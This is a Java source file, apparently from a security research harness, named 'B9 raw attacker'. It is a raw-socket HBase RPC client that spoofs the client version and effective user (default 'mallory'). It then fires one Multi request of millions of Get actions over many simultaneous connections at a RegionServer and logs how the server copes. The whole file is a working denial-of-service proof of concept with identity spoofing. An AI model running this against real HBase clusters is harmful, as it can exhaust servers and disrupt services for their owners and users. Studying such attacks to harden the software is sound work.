// B9 raw attacker (design §2.5, D/B/RAW-S arms; adapted from B6's B6Client): raw-socket HBase RPC client. Opens k
// connections to the RegionServer, sends the 6-byte preamble and a hand-built ConnectionHeader that ALWAYS carries
// version_info "2.6.7" (major 2, minor 6), so retryImmediatelySupported = true and the multi cap applies. The one
// Multi request (one RegionAction{region of b9, atomic=false, action[i]{index i, get{row "r"}}}, i < N) is serialized
// ONCE and the same bytes are sent on every connection (call id 1 on each), released by one barrier.
// Each response is read STREAMING: 4-byte total, delimited ResponseHeader, then the MultiResponse is walked field by
// field (hand-rolled varint reader) counting results and exceptions, exception class names, and the length of the
// first exception's value (plus min/max), then the cell block is drained into a 1 MiB scratch buffer. Holds no response.
//
// Usage: java -Xmx2g -cp "$H/lib/*:$H/lib/client-facing-thirdparty/*:classes" B9Raw --host H --port 16020
//          --region-hex <hex of region name> --n 2500000 --k 30 [--user mallory]
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

import org.apache.hbase.thirdparty.com.google.protobuf.ByteString;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos;
import org.apache.hadoop.hbase.shaded.protobuf.generated.HBaseProtos;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos;

public class B9Raw {
  static String host = "localhost"; static int port = 16020; static String regionHex; static int n = 2500000, k = 1;
  static String user = "mallory";
  static final long T0 = System.currentTimeMillis();

  static synchronized void log(String s) {
    System.out.println(String.format("%d +%.3f %s", System.currentTimeMillis(), (System.currentTimeMillis() - T0) / 1000.0, s));
    System.out.flush();
  }

  static byte[] hex(String h) {
    byte[] b = new byte[h.length() / 2];
    for (int i = 0; i < b.length; i++) b[i] = (byte) Integer.parseInt(h.substring(2 * i, 2 * i + 2), 16);
    return b;
  }

  static byte[] connectionHeader() {
    return RPCProtos.ConnectionHeader.newBuilder()
      .setUserInfo(RPCProtos.UserInformation.newBuilder().setEffectiveUser(user))
      .setServiceName("ClientService")
      .setCellBlockCodecClass("org.apache.hadoop.hbase.codec.KeyValueCodec")
      .setVersionInfo(HBaseProtos.VersionInfo.newBuilder().setVersion("2.6.7").setUrl("b9-harness").setRevision("b9")
        .setUser("b9").setDate("2026-12-09").setSrcChecksum("b9").setVersionMajor(2).setVersionMinor(6))
      .build().toByteArray();
  }

  static byte[] multiFrame(byte[] region) throws IOException {
    RPCProtos.RequestHeader rh = RPCProtos.RequestHeader.newBuilder().setCallId(1).setMethodName("Multi")
      .setRequestParam(true).build();
    ClientProtos.RegionAction.Builder ra = ClientProtos.RegionAction.newBuilder()
      .setRegion(HBaseProtos.RegionSpecifier.newBuilder()
        .setType(HBaseProtos.RegionSpecifier.RegionSpecifierType.REGION_NAME).setValue(ByteString.copyFrom(region)))
      .setAtomic(false);
    ClientProtos.Get get = ClientProtos.Get.newBuilder().setRow(ByteString.copyFromUtf8("r")).build();
    for (int i = 0; i < n; i++) ra.addAction(ClientProtos.Action.newBuilder().setIndex(i).setGet(get));
    ClientProtos.MultiRequest mr = ClientProtos.MultiRequest.newBuilder().addRegionAction(ra).build();
    ByteArrayOutputStream bo = new ByteArrayOutputStream(64 + mr.getSerializedSize() + 16);
    rh.writeDelimitedTo(bo);
    mr.writeDelimitedTo(bo);
    byte[] body = bo.toByteArray();
    byte[] f = new byte[4 + body.length];
    f[0] = (byte) (body.length >>> 24); f[1] = (byte) (body.length >>> 16); f[2] = (byte) (body.length >>> 8); f[3] = (byte) body.length;
    System.arraycopy(body, 0, f, 4, body.length);
    return f;
  }

  /** Minimal streaming protobuf reader over a DataInputStream with a byte position. */
  static final class R {
    final DataInputStream in; long pos = 0; final byte[] scratch = new byte[1 << 20];
    R(DataInputStream in) { this.in = in; }
    int b() throws IOException { int x = in.read(); if (x < 0) throw new EOFException("EOF at " + pos); pos++; return x; }
    long varint() throws IOException { long r = 0; for (int s = 0; s < 64; s += 7) { int x = b(); r |= (long) (x & 0x7f) << s; if ((x & 0x80) == 0) return r; } throw new IOException("bad varint"); }
    void skip(long len) throws IOException { while (len > 0) { int r = (int) Math.min(scratch.length, len); in.readFully(scratch, 0, r); pos += r; len -= r; } }
    byte[] bytes(int len) throws IOException { byte[] x = new byte[len]; in.readFully(x); pos += len; return x; }
    void skipField(int wt) throws IOException {
      switch (wt) { case 0: varint(); break; case 1: skip(8); break; case 2: skip(varint()); break; case 5: skip(4); break;
        default: throw new IOException("wire type " + wt); }
    }
  }

  static final class Stats { long results, exc, regionExc, firstValLen = -1, minValLen = Long.MAX_VALUE, maxValLen = -1, valBytes;
    String firstValHead; Map<String, Long> names = new TreeMap<>(); }

  static String readPair(R r, long end, Stats st, boolean count) throws IOException {
    String name = null; long vlen = -1;
    while (r.pos < end) {
      long tag = r.varint(); int f = (int) (tag >>> 3), wt = (int) (tag & 7);
      if (f == 1 && wt == 2) name = new String(r.bytes((int) r.varint()), "UTF-8");
      else if (f == 2 && wt == 2) {
        vlen = r.varint();
        if (count && st.firstValLen < 0) { byte[] v = r.bytes((int) vlen); st.firstValLen = vlen;
          String s = new String(v, "UTF-8"); st.firstValHead = s.length() > 200 ? s.substring(0, 200) : s; }
        else r.skip(vlen);
      } else r.skipField(wt);
    }
    if (count && vlen >= 0) { st.minValLen = Math.min(st.minValLen, vlen); st.maxValLen = Math.max(st.maxValLen, vlen); st.valBytes += vlen; }
    return name;
  }

  static void readRoe(R r, long end, Stats st) throws IOException {
    while (r.pos < end) {
      long tag = r.varint(); int f = (int) (tag >>> 3), wt = (int) (tag & 7);
      if (f == 2 && wt == 2) { r.skip(r.varint()); st.results++; }
      else if (f == 3 && wt == 2) { long l = r.varint(); String nm = readPair(r, r.pos + l, st, true); st.exc++; st.names.merge(nm, 1L, Long::sum); }
      else r.skipField(wt);
    }
  }

  static void readRar(R r, long end, Stats st) throws IOException {
    while (r.pos < end) {
      long tag = r.varint(); int f = (int) (tag >>> 3), wt = (int) (tag & 7);
      if (f == 1 && wt == 2) { long l = r.varint(); readRoe(r, r.pos + l, st); }
      else if (f == 2 && wt == 2) { long l = r.varint(); String nm = readPair(r, r.pos + l, st, false); st.regionExc++; st.names.merge("regionException:" + nm, 1L, Long::sum); }
      else r.skipField(wt);
    }
  }

  public static void main(String[] a) throws Exception {
    for (int i = 0; i < a.length; i += 2) {
      switch (a[i]) {
        case "--host": host = a[i + 1]; break;
        case "--port": port = Integer.parseInt(a[i + 1]); break;
        case "--region-hex": regionHex = a[i + 1]; break;
        case "--n": n = Integer.parseInt(a[i + 1]); break;
        case "--k": k = Integer.parseInt(a[i + 1]); break;
        case "--user": user = a[i + 1]; break;
        default: throw new IllegalArgumentException(a[i]);
      }
    }
    final byte[] region = hex(regionHex);
    final byte[] hdr = connectionHeader();
    log("start host=" + host + " port=" + port + " n=" + n + " k=" + k + " vi=2.6.7 user=" + user
      + " regionName=" + new String(region, "UTF-8") + " connHeaderBytes=" + hdr.length);
    final byte[] frame = multiFrame(region);
    log("request frame bytes " + frame.length + " (" + String.format("%.2f", (frame.length - 4.0) / n) + " B per action); k x frame = " + (long) frame.length * k);
    final CountDownLatch ready = new CountDownLatch(k);
    final CountDownLatch go = new CountDownLatch(1);
    final AtomicLong totalResults = new AtomicLong(), totalExc = new AtomicLong(), totalCellBytes = new AtomicLong();
    final AtomicInteger okCalls = new AtomicInteger(), failedConns = new AtomicInteger();
    List<Thread> ts = new ArrayList<>();
    for (int c = 0; c < k; c++) {
      final int cid = c;
      Thread t = new Thread(() -> {
        Socket s = null;
        try {
          s = new Socket();
          s.setTcpNoDelay(true);
          s.setSoTimeout(30 * 60 * 1000);
          s.connect(new InetSocketAddress(host, port), 10000);
          OutputStream out = new BufferedOutputStream(s.getOutputStream(), 1 << 16);
          DataInputStream din = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 20));
          DataOutputStream dout = new DataOutputStream(out);
          dout.write(new byte[] { 'H', 'B', 'a', 's', 0, 80 });
          dout.writeInt(hdr.length);
          dout.write(hdr);
          dout.flush();
          ready.countDown();
          go.await();
          long tSend = System.currentTimeMillis();
          out.write(frame);
          out.flush();
          log("conn " + cid + " sent multi, " + frame.length + " B in " + (System.currentTimeMillis() - tSend) / 1000.0 + " s");
          int total = din.readInt();
          long tFirst = System.currentTimeMillis();
          RPCProtos.ResponseHeader rh = RPCProtos.ResponseHeader.parseDelimitedFrom(din);
          String what; Stats st = new Stats(); long pb = 0;
          if (rh.hasException()) {
            what = "EXCEPTION " + rh.getException().getExceptionClassName() + ": " + rh.getException().getStackTrace().split("\n")[0];
          } else {
            R r = new R(din);
            pb = r.varint();
            long end = r.pos + pb;
            while (r.pos < end) {
              long tag = r.varint(); int f = (int) (tag >>> 3), wt = (int) (tag & 7);
              if (f == 1 && wt == 2) { long l = r.varint(); readRar(r, r.pos + l, st); } else r.skipField(wt);
            }
            what = "results=" + st.results + " exceptions=" + st.exc + " " + st.names + " multiResponseBytes=" + pb
              + " excValueLen first/min/max=" + st.firstValLen + "/" + (st.exc > 0 ? st.minValLen : -1) + "/" + st.maxValLen
              + " pbPerException=" + (st.exc > 0 ? String.format("%.1f", (double) pb / st.exc) : "-")
              + " firstValHead=" + (st.firstValHead == null ? "-" : st.firstValHead.replace('\n', '|').replace('\t', ' '));
          }
          long cb = rh.hasCellBlockMeta() ? (rh.getCellBlockMeta().getLength() & 0xffffffffL) : 0;
          R r2 = new R(din); r2.skip(cb);
          long tEnd = System.currentTimeMillis();
          okCalls.incrementAndGet(); totalResults.addAndGet(st.results); totalExc.addAndGet(st.exc); totalCellBytes.addAndGet(cb);
          log("conn " + cid + " callId=" + rh.getCallId() + " frameTotal=" + (total & 0xffffffffL)
            + " cellBlock=" + cb + " ttfb_s=" + (tFirst - tSend) / 1000.0 + " done_s=" + (tEnd - tSend) / 1000.0 + " " + what);
        } catch (Throwable e) {
          failedConns.incrementAndGet();
          log("conn " + cid + " ERROR " + e);
          ready.countDown();
        } finally {
          try { if (s != null) s.close(); } catch (IOException e) { }
        }
      }, "conn-" + c);
      ts.add(t);
      t.start();
    }
    ready.await();
    log("all " + k + " connections set up; releasing barrier");
    go.countDown();
    for (Thread t : ts) t.join();
    log("END okCalls=" + okCalls + " failedConns=" + failedConns + " results=" + totalResults + " exceptions=" + totalExc
      + " cellBlockBytes=" + totalCellBytes);
  }
}
